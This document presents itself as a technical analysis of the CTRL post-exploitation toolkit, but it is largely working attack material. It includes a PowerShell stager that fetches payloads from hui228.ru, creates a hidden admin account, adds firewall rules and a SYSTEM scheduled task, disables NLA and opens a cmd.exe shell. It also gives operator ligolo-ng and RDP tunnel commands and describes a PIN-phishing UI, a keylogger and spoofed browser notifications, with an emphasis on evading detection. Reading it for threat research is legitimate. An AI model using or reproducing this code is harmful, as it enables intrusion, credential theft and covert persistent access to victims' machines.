# CTRL Toolkit — Technical Analysis

> Deep-dive technical analysis of the CTRL post-exploitation toolkit.

Based on Censys research (February 2026) — Adapted with ligolo-ng tunneling.

---

## Executive Summary

**CTRL** is a sophisticated, **purpose-built**, **single-operator** post-exploitation toolkit discovered by Censys in February 2026. Unlike commodity RATs, CTRL prioritizes **operational security** over feature breadth by routing all C2 interaction through reverse tunnels to RDP sessions.

### Key Differentiators

1. **No network-detectable C2 beacons** — All commands via local named pipes
2. **No hard-coded C2 addresses** in binaries — Downloaded at runtime
3. **Minimal network artifacts** — Only RDP traffic visible (via ligolo tunnel)
4. **Dual-mode architecture** — Single binary functions as both server and client

---

## Attack Chain Analysis

### Stage 0: Initial Infection Vector

**LNK Dropper**: `Private Key #kfxm7p9q_yek.lnk`

- **Icon**: Folder icon (shell32.dll index 3) to trick users
- **Target**: `powershell.exe`
- **Arguments**: Hidden window + bypass execution policy + Base64 stager
- **ShowCommand**: `SW_SHOWMINNOACTIVE` (7) — Minimized and hidden

```
[LNK File] → powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -Command "..."
```

**Execution Flow**:
1. User double-clicks LNK (thinking it's a folder)
2. PowerShell launches silently in background
3. Wipes existing persistence from Startup folder
4. Decodes Base64 blob and executes in memory

---

### Stage 1: PowerShell Stager (In-Memory)

Decoded from Base64, runs entirely in memory without touching disk.

#### Step 1.1: C2 Connectivity Test

```powershell
$C2Host = "hui228.ru"
$C2Port = 7000

# TCP connectivity check 
$tcpClient = New-Object System.Net.Sockets.TcpClient
$connect = $tcpClient.BeginConnect($C2Host, $C2Port, $null, $null)
$wait = $connect.AsyncWaitHandle.WaitOne(3000, $false)

if (-not $wait) {
    exit  # Silently exit if C2 unreachable
}
```

**Purpose**: Avoid crashing or generating errors if C2 is offline.

---

#### Step 1.2: Payload Downloads

```powershell
$PayloadURL = "http://hui228.ru:8080"
$InstallDir = "C:\Temp"

# Download stage-2 payloads
$Payloads = @{
    "ctrl.exe" = "$InstallDir\ctrl.exe"
    "ligolo_agent.exe" = "$InstallDir\ligolo_agent.exe"
    "credential_phish.exe" = "$InstallDir\credential_phish.exe"
    "keylogger.dll" = "$InstallDir\keylogger.dll"
    "rdp_enabler.exe" = "$InstallDir\rdp_enabler.exe"
}

foreach ($payload in $Payloads.Keys) {
    $webClient = New-Object System.Net.WebClient
    $webClient.DownloadFile("$PayloadURL/$payload", $Payloads[$payload])
}
```

**OPSEC Note**: No hard-coded payloads in LNK or stager. All downloaded at runtime.

---

#### Step 1.3: Backdoor User Creation

```powershell
$BackdoorUser = "BackdoorAdmin"
$BackdoorPass = "P@ssw0rd!2026#Secure"

# Create local admin user
$Password = ConvertTo-SecureString $BackdoorPass -AsPlainText -Force
New-LocalUser -Name $BackdoorUser -Password $Password `
    -FullName "System Administrator" `
    -Description "System Maintenance Account"

# Add to Administrators group
Add-LocalGroupMember -Group "Administrators" -Member $BackdoorUser

# Hide from login screen
$regPath = "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\SpecialAccounts\UserList"
Set-ItemProperty -Path $regPath -Name $BackdoorUser -Value 0 -Type DWord
```

**Purpose**: Persistent admin access even if original user logs off.

---

#### Step 1.4: Firewall Configuration

```powershell
# Allow RDP inbound
netsh advfirewall firewall add rule name="Remote Desktop" dir=in action=allow protocol=TCP localport=3389

# Allow reverse shell inbound (accessed via ligolo tunnel)
netsh advfirewall firewall add rule name="System Diagnostics" dir=in action=allow protocol=TCP localport=5267

# Allow ligolo-ng agent outbound
netsh advfirewall firewall add rule name="System Updates" dir=out action=allow protocol=TCP localport=7000
```

---

#### Step 1.5: Persistence (Scheduled Task)

```powershell
$TaskName = "SystemMaintenanceTask"

# Action: Launch ligolo + ctrl.exe at logon + every 30 min
$Action = New-ScheduledTaskAction -Execute "powershell.exe" -Argument `
    "-WindowStyle Hidden -Command \"Start-Process '$InstallDir\ligolo_agent.exe' ...; Start-Process '$InstallDir\ctrl.exe' server ...\""

$TriggerLogon = New-ScheduledTaskTrigger -AtLogOn
$TriggerRepeat = New-ScheduledTaskTrigger -Once -At (Get-Date) `
    -RepetitionInterval (New-TimeSpan -Minutes 30) -RepetitionDuration (New-TimeSpan -Days 9999)

Register-ScheduledTask -TaskName $TaskName -Action $Action `
    -Trigger $TriggerLogon,$TriggerRepeat -User "SYSTEM" -RunLevel Highest
```

**Persistence Mechanisms**:
- ✅ Scheduled task (logon + periodic)
- ✅ Backdoor user account
- ✅ RDP enabled
- ❌ No registry run keys (less common detection)

---

#### Step 1.6: Enable RDP & Launch RDP Wrapper

```powershell
# Enable RDP
Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server" `
    -Name "fDenyTSConnections" -Value 0

# Disable NLA (Network Level Authentication) for easier access
Set-ItemProperty -Path "HKLM:\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" `
    -Name "UserAuthentication" -Value 0

# Launch RDP enabler (patches termsrv.dll for unlimited concurrent sessions)
Start-Process "$InstallDir\rdp_enabler.exe" -WindowStyle Hidden
```

**Purpose**: Enable multiple simultaneous RDP sessions (bypasses Windows licensing).

---

#### Step 1.7: Launch ligolo-ng Agent

```powershell
Start-Process "$InstallDir\ligolo_agent.exe" `
    -ArgumentList "-connect $C2Host:$C2Port -ignore-cert" `
    -WindowStyle Hidden
```

**Purpose**: Establish encrypted reverse tunnel to operator's ligolo-ng server.

---

#### Step 1.8: Launch CTRL Management Platform (Server Mode)

```powershell
Start-Process "$InstallDir\ctrl.exe" -ArgumentList "server" -WindowStyle Hidden
```

**Purpose**: Start local C2 server listening on named pipe `\\.\pipe\ctrl_management`.

---

#### Step 1.9: Spawn Reverse Shell

```powershell
# TCP listener on port 5267 (accessed via ligolo tunnel)
while ($true) {
    $listener = [System.Net.Sockets.TcpListener]::new([System.Net.IPAddress]::Any, 5267)
    $listener.Start()
    $client = $listener.AcceptTcpClient()
    $stream = $client.GetStream()
    
    # Spawn cmd.exe and pipe I/O
    $process = [System.Diagnostics.Process]::new()
    $process.StartInfo.FileName = "cmd.exe"
    $process.Start()
    
    # Pipe input/output between TCP stream and cmd.exe
    # ... (omitted for brevity)
}
```

**Purpose**: Backup access method if RDP fails.

---

### Stage 2: ligolo-ng Tunnel Architecture

#### Operator → Victim Network Flow

```
[Operator C2 Server]
    ↓
ligolo-proxy (listening on 0.0.0.0:7000)
    ↓ (TLS-encrypted tunnel)
ligolo-agent.exe (on victim)
    ↓ (local loopback)
[Victim Services: RDP port 3389, Shell port 5267]
```

#### Tunnel Setup Commands (Operator Side)

```bash
# 1. Start ligolo-ng server
ligolo-proxy -selfcert -laddr 0.0.0.0:7000

# 2. Wait for agent connection (victim clicks LNK)
# Agent appears in session list

# 3. Select session
ligolo-ng> session

# 4. Create listener for RDP
ligolo-ng> listener_add --addr 0.0.0.0:33890 --to 127.0.0.1:3389

# 5. RDP from operator machine
xfreerdp /u:BackdoorAdmin /p:P@ssw0rd!2026#Secure /v:C2_SERVER_IP:33890
```

**Key Advantage over FRP**:
- Layer 3 tunnel (can route entire subnets)
- TLS-encrypted (looks like HTTPS/VPN)
- Dynamic listener creation (no config files)
- Better OPSEC (fewer IOCs)

---

### Stage 3: CTRL Management Platform Architecture

#### Dual-Mode Design

```
┌─────────────────────────────────────────────────────────┐
│                  ctrl.exe (Victim)                      │
│  Mode: server                                           │
│  ┌───────────────────────────────────────────────────┐  │
│  │  Named Pipe Server                                 │  │
│  │  \\.\pipe\ctrl_management                          │  │
│  │                                                    │  │
│  │  Commands: sysinfo, phish, keylog, toast, shell   │  │
│  └───────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────┘
                       ↕ (Inter-Process Communication)
┌─────────────────────────────────────────────────────────┐
│                ctrl.exe client (Operator)               │
│  Mode: client                                           │
│  Launched via RDP session (through ligolo tunnel)       │
│  ┌───────────────────────────────────────────────────┐  │
│  │  Named Pipe Client                                 │  │
│  │  Sends commands to server                          │  │
│  │  Receives JSON responses                           │  │
│  └───────────────────────────────────────────────────┘  │
└─────────────────────────────────────────────────────────┘
```

#### Why Named Pipes?

1. **Local-only communication** — No network traffic
2. **Fast IPC** — Lower latency than TCP loopback
3. **Stealthy** — Doesn't generate network logs
4. **Cross-session** — Works across different user sessions

---

### Stage 4: Credential Harvesting

#### Windows Hello/PIN Phishing UI

**Launch**:
```bash
# Operator via RDP:
C:\Temp> ctrl.exe client --command phish
```

**UI Behavior**:
1. **Mimics Windows Hello prompt** — Authentic look and feel
2. **Topmost window** — Always stays on top
3. **Blocks escape attempts**:
   - Alt+Tab → Blocked
   - Alt+F4 → Blocked
   - Win key → Blocked
   - Close button (X) → Disabled
4. **PIN validation** — Uses UI automation (SendKeys) to test against real Windows auth
5. **Loops on invalid PIN** — Shows error, asks to re-enter
6. **Logs captured PIN** to `C:\Temp\keylog.txt`:
   ```
   [STEALUSER PIN CAPTURED] 2026-03-30T14:32:10
   User: john.doe
   PIN: 1234
   Attempt: 1
   --------------------------------------------------
   ```
7. **Remains open after success** — Operator manually closes it

**Detection Evasion**:
- No network communication (runs locally)
- No registry modifications
- No persistence (one-time execution)
- User believes it's a legitimate Windows prompt

---

### Stage 5: Keylogging

**Launch**:
```bash
# Operator via RDP:
C:\Temp> ctrl.exe client --command "keylog start"
```

**Implementation**:
- Low-level keyboard hook (Windows API: `SetWindowsHookEx`)
- Captures all keystrokes system-wide
- Logs to `C:\Temp\keylog.txt` with:
  - Timestamps
  - Active window title (context)
  - Special keys (Enter, Backspace, etc.)

**Example Log**:
```
[2026-03-30 14:35:22] Window: Microsoft Outlook - Inbox
admin@company.com
[TAB]
SecretP@ssw0rd123!
[ENTER]

[2026-03-30 14:36:05] Window: Chrome - Company Banking Login
username: john.doe
[TAB]
banking_password_2026
```

**Exfiltration**:
```bash
# Operator dumps keylog via RDP:
C:\Temp> ctrl.exe client --command "keylog dump"
# Or simply: type C:\Temp\keylog.txt
```

---

### Stage 6: Toast Notifications (Social Engineering)

**Launch**:
```bash
C:\Temp> ctrl.exe client --command "toast --browser chrome --message 'Update your password'"
```

**Mimics browsers**:
- Google Chrome
- Microsoft Edge
- Brave, Opera, Opera GX, Vivaldi, Yandex, Iron

**Purpose**:
- Trick user into visiting phishing sites
- Deliver additional payloads
- Credential theft via fake update prompts

---

## OPSEC Analysis

### What Makes CTRL Stealthy?

1. **No C2 beacon pattern**
   - Traditional RATs: periodic HTTP/DNS beacons
   - CTRL: Only RDP traffic (blends with legitimate admin activity)

2. **No hard-coded IOCs**
   - C2 addresses downloaded at runtime
   - Payloads fetched from HTTP (easily changed)

3. **Named pipe C2 architecture**
   - All commands stay local to victim
   - Network only sees RDP traffic

4. **Legitimate-looking processes**
   - Scheduled tasks with benign names
   - User accounts with generic descriptions
   - Firewall rules named "System Updates"

5. **Minimal forensic artifacts**
   - PowerShell stager runs in memory
   - Logs to non-standard location (`C:\Temp`)
   - No event log manipulation (less suspicious)

---

## CTRL vs. Commodity RATs

| Feature | CTRL | Commodity RAT (e.g., Cobalt Strike) |
|---------|------|-------------------------------------|
| **C2 Protocol** | RDP via ligolo tunnel | HTTP/HTTPS beacons |
| **Detection Risk** | Low (looks like admin RDP) | Medium-High (known beacon patterns) |
| **Feature Set** | Minimal (creds, keylog, RDP) | Extensive (lateral movement, etc.) |
| **Operator Model** | Single operator | Team collaboration |
| **Network Artifacts** | RDP traffic only | HTTP headers, user-agents, JA3 |
| **Forensic Artifacts** | Named pipes, local files | Registry, services, processes |
| **OPSEC Priority** | ⭐⭐⭐⭐⭐ | ⭐⭐⭐ |

---


